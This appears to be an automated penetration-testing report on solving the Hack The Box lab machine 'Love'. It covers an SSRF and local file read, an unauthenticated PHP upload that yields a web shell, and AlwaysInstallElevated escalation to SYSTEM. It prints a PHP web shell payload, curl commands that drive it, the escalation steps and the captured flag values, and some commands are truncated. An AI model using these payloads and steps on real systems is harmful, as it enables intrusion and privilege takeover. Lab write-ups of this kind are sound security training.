# Love (HTB machine 344)

- **Difficulty** 39 (Easy), Windows
- **Started** 2026-11-27T05:22:03Z, IP `10.129.48.103`
- **ArTeX task** 101
- **User flag** `dba9fd303104f9b704e9fcf09fc8aaf4` — accepted
- **Root flag** `5a8d5084de5d05c206677faa0fec37c0` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 176 blobs referencing `10.129.48.103`.
- ArTeX task `101`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **high** — Server-Side Request Forgery / local file read in staging.love.htb beta.php (finding #196, `ssrf`)
  - **critical** — Unauthenticated PHP file upload -> RCE in /admin/voters_add.php (finding #197, `unrestricted-file-upload`)
  - **critical** — AlwaysInstallElevated policy -> SYSTEM via crafted MSI (CustomAction Type 3106) (finding #198, `alwaysinstallelevated`)

## Evidence-backed expansion

### Enumeration

- Asset: staging.love.htb → 10.129.48.103:80 (Apache/2.4.46 (Win64), PHP/7.3.27, XAMPP path C:\xampp\htdocs\omrs). (finding #196)
- Endpoint: POST /beta.php — form fileform, input name=file, submit button name=read; the same handler is reachable at http://10.129.48.103/beta.php with Host: staging.love.htb. (finding #196)
- Parameter: file (accepts http://, https:// and file:// schemes — the last enables filesystem reads). (finding #196)
- Supporting attack surface: internal Flask/"Password Dashboard" service on 127.0.0.1:5000 (not exposed externally); love.htb/admin Voting System panel on the same host. (finding #196)
- Asset: love.htb → 10.129.48.103 (HTTP/80), XAMPP on Windows 10 build 19042, Apache/2.4.46 (Win64), PHP/7.3.27. (finding #197)
- Vulnerable endpoint: POST /admin/voters_add.php (multipart/form-data), parameter photo (plus firstname, lastname, password, add). (finding #197)
- Sibling endpoints that share the same unauthenticated admin include and should be reviewed with the same fix: admin/voters.php, admin/profile_update.php, admin/config_save.php (all rendered/actionable with no session; admin/voters.php returned the full 22,332-byte … (finding #197)
- Storage sink: C:\xampp\htdocs\omrs\images\ (directory listing enabled — Index of /images returns 200). (finding #197)
- Version note: the voting app is the 2018-era "omrs" code base shipped with HTB Love; the defect is in the app's own upload handler, not in the XAMPP stack itself. (finding #197)
- Host 10.129.48.103 (LOVE, Windows 10 build 19042, XAMPP/Apache, PHP 7.3.27). (finding #198)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #196 (high, `ssrf`) — Server-Side Request Forgery / local file read in staging.love.htb beta.php**
- **Attack path:** The staging vhost staging.love.htb (10.129.48.103:80, Apache/2.4.46 Win64 + PHP/7.3.27) ships a "Free File Scanner" endpoint /beta.php that takes a user-supplied URL in the file parameter and fetches it server-side with no scheme, host or path validation, then echoes the fetched bytes back to the caller. This yields a full Server-Side Request Forgery that also works as an arbitrary local file read: the handler fetched the internal-only service http://127.0.0.1:5000/ and returned the Voting System administrator password, and file:///C:/Windows/win.ini returned the host's win.ini.
- **Reproduction / commands:** (1) Add the HTB vhosts to the local resolver (no DNS for these names): echo '10.129.48.103 staging.love.htb love.htb' >> /etc/hosts (2) Confirm the scanner form exists: curl -s --noproxy '*' --resolve staging.love.htb:80:10.129.48.103 http://staging.love.htb/beta.php (form posts to /beta.php, field file, button read). (3) SSRF to the internal-only service and read the credential out of the echoed page: curl -s --noproxy '*' --resolve staging.love.htb:80:10.129.48.103 \ http://staging.love.htb/beta.php -o p5000.html wc -c p5000.html # 9591 grep -oE 'Creds[^<]*' p5000.html # -> Creds … (4) Local file read: curl -s --noproxy '*' -H 'Host: staging.love.htb' \ http://10.129.48.103/beta.php -o resp.html wc -c resp.html # 5089 grep -n -i '16-bit\ | \[fonts\]' resp.html # -> 93:; for 16-bit app support # -> 94:[fonts]

**Finding #197 (critical, `unrestricted-file-upload`) — Unauthenticated PHP file upload -> RCE in /admin/voters_add.php**
- **Attack path:** The voting-system application hosted at love.htb (10.129.48.103, XAMPP/Apache 2.4.46 Win64, PHP 7.3.27) exposes its administrative voter-creation handler /admin/voters_add.php without any authentication or session check. The handler accepts a multipart photo upload and stores it in the world-readable web directory C:\xampp\htdocs\omrs\images\ keeping the attacker-supplied filename and extension. Uploading pwn.php and requesting it over HTTP executes arbitrary PHP/OS commands as LOVE\phoebe, giving an unauthenticated attacker a web shell on the host (the user flag was read through it).
- **Reproduction / commands:** (1) Resolve the vhost (no DNS in the test environment): 10.129.48.103 love.htb in /etc/hosts, or use curl --resolve love.htb:80:10.129.48.103; always with --noproxy '*'. (2) Create the payload: printf '<?php echo "PWNED-".php_uname(); if(isset($_GET["c"])){system($_GET["c"]);} ?>' > pwn.php (3) Upload it with no cookies and no session (step that succeeded): → HTTP/1.1 302 Found, location: voters.php. (4) Confirm the file is served from the web root: curl -s --noproxy '*' --resolve love.htb:80:10.129.48.103 http://love.htb/images/ → directory listing now contains pwn.php.

**Finding #198 (critical, `alwaysinstallelevated`) — AlwaysInstallElevated policy -> SYSTEM via crafted MSI (CustomAction Type 3106)**
- **Attack path:** On host LOVE (10.129.48.103, Windows 10 build 19042), the Windows Installer policy AlwaysInstallElevated is enabled in *both* HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer and HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer (both REG_DWORD 0x1). This lets any local user run an arbitrary MSI package with elevated (SYSTEM) rights via msiexec. A copy of the on-disk package C:\Windows\Installer\14573.msi was rewritten — PackageCode/ProductCode/ProductName/ProductVersion changed, the blocking CA_LaunchCondition row deleted, and a deferred, no-impersonate CustomAction (Type 3106, Source=SystemFolder, Target=cmd.exe /c ...) inserted at sequence 1600 — and executed with msiexec /i q.msi …
- **Reproduction / commands:** (1) Confirm both policy keys from an unprivileged context: R='--resolve love.htb:80:10.129.48.103' curl -s --noproxy '*' $R -G --data-urlencode \ 'c=reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer" /v AlwaysInstallElevated & reg query … (2) Confirm the shell is not already privileged: ...c=whoami /groups → Mandatory Label\Medium Mandatory Level. (3) Deliver the package-builder script (as a "photo" through the upload endpoint, or any writable path). The script is the PoC in the next section; it must run as the low-privileged user, not as admin. (4) Execute the builder as phoebe, then run the resulting package: curl -s --noproxy '*' $R -G --data-urlencode 'c=powershell -ExecutionPolicy Bypass -File C:\xampp\htdocs\omrs\images\q.ps1' http://love.htb/images/pwn.php curl -s --noproxy '*' $R -G --data-urlencode 'c=cmd …

### Privilege escalation

- **Finding #196 (high) — Server-Side Request Forgery / local file read in staging.love.htb beta.php:** The staging vhost staging.love.htb (10.129.48.103:80, Apache/2.4.46 Win64 + PHP/7.3.27) ships a "Free File Scanner" endpoint /beta.php that takes a user-supplied URL in the file parameter and fetches it server-side with no scheme, host or path validation, then echoes the fetched bytes back to the caller. This yields a full Server-Side Request Forgery that also works as an arbitrary local file read: the handler fetched the internal-only service http://127.0.0.1:5000/ and …
- **Finding #197 (critical) — Unauthenticated PHP file upload -> RCE in /admin/voters_add.php:** The voting-system application hosted at love.htb (10.129.48.103, XAMPP/Apache 2.4.46 Win64, PHP 7.3.27) exposes its administrative voter-creation handler /admin/voters_add.php without any authentication or session check. The handler accepts a multipart photo upload and stores it in the world-readable web directory C:\xampp\htdocs\omrs\images\ keeping the attacker-supplied filename and extension. Uploading pwn.php and requesting it over HTTP executes arbitrary PHP/OS commands …
- **Finding #198 (critical) — AlwaysInstallElevated policy -> SYSTEM via crafted MSI (CustomAction Type 3106):** On host LOVE (10.129.48.103, Windows 10 build 19042), the Windows Installer policy AlwaysInstallElevated is enabled in *both* HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer and HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer (both REG_DWORD 0x1). This lets any local user run an arbitrary MSI package with elevated (SYSTEM) rights via msiexec. A copy of the on-disk package C:\Windows\Installer\14573.msi was rewritten — PackageCode/ProductCode/ProductName/ProductVersion …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 344).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=101` has status `done`, completed `2026-11-27T05:36:12.853148+00:00`.
- Findings recorded for this task: 3 (finding IDs #196, #197, #198).
- Measured impact recorded in finding reports: #196: 3 of 3 URLs in a single verification loop returned attacker-selected target-side content: http://127.0.0.1:5000/ → 9,591 bytes, http://localhost:5000/ (alternate host form, same result) → 9,591 bytes, file:///C:/Windows/win.ini → 5,089 bytes. 2 of 2 payload classes worked … | #197: Upload attempts by the client: 2. Of these, 1 landed a file under /images/ as pwn.php (the second attempt, MIME image/jpeg, filename=pwn.php); the first attempt (MIME application/x-php, no add=add field) returned the same 302 but /images/pwn.php was still 404 afterwards. So the …

### Source references

- Queue entry: `notes/queue.json` (id 344, slug `love-344`, state `solved`, retired `true`).
- Task record: `data/tasks/101/` (42 files; task name `HTB Love (10.129.48.103)`).
- Local ARTEX task DB findings: #196, #197, #198.
- Captured transcripts: `data/transcripts/conv-197.jsonl`, `data/transcripts/conv-198.jsonl`, `data/transcripts/conv-199.jsonl`, `data/transcripts/exp101-planner.jsonl`, `data/transcripts/exp101-worker-i1310.jsonl`, `data/transcripts/exp101-worker-i1317.jsonl`, `data/transcripts/exp101-worker-i1319.jsonl`, `data/transcripts/exp101-worker-i1321.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 176 blobs referencing `10.129.48.103`.
- Historical ARTEX run log: `.work/logs/box-344.log` (main checkout).
